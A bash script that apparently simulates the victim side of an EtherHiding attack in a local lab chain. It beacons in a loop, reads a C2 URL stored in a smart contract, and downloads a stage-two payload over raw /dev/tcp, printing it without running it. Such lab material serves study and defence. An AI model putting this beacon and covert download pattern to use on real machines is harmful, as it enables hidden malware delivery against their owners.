#!/usr/bin/env bash
set -euo pipefail

RPC="http://chain:8545"
# First contract deployed by anvil account0 at nonce 0 -> deterministic address.
DROPPER="0x5FbDB2315678afecb367f032d93F642f64180aa3"

echo "[victim] waiting for chain + deployed contract..."
until cast code "$DROPPER" --rpc-url "$RPC" 2>/dev/null | grep -q '^0x[0-9a-f]'; do
  sleep 2
done

echo "[victim] chain up. starting beacon loop."
while true; do
  # EtherHiding core: free read-only call every beacon -> picks up C2 rotation live.
  C2_URL=$(cast call "$DROPPER" "c2()(string)" --rpc-url "$RPC")
  C2_URL=${C2_URL#\"}; C2_URL=${C2_URL%\"}   # cast wraps strings in quotes
  echo "[victim] eth_call -> C2 = $C2_URL"

  # parse http://host:port/path  (no curl/wget needed -> bash /dev/tcp)
  hostport=${C2_URL#http://}; path=/${hostport#*/}; hostport=${hostport%%/*}
  host=${hostport%%:*}; port=${hostport##*:}

  if exec 3<>"/dev/tcp/$host/$port"; then
    printf 'GET %s HTTP/1.0\r\nHost: %s\r\n\r\n' "$path" "$host" >&3
    body=$(cat <&3 | sed '1,/^\r\{0,1\}$/d')
    exec 3>&- || true
    echo "[victim] fetched stage2 payload (NOT executed):"
    echo "----------------------------------------------"
    echo "$body"
    echo "----------------------------------------------"
  else
    echo "[victim] C2 unreachable, retrying"
  fi
  sleep 15
done
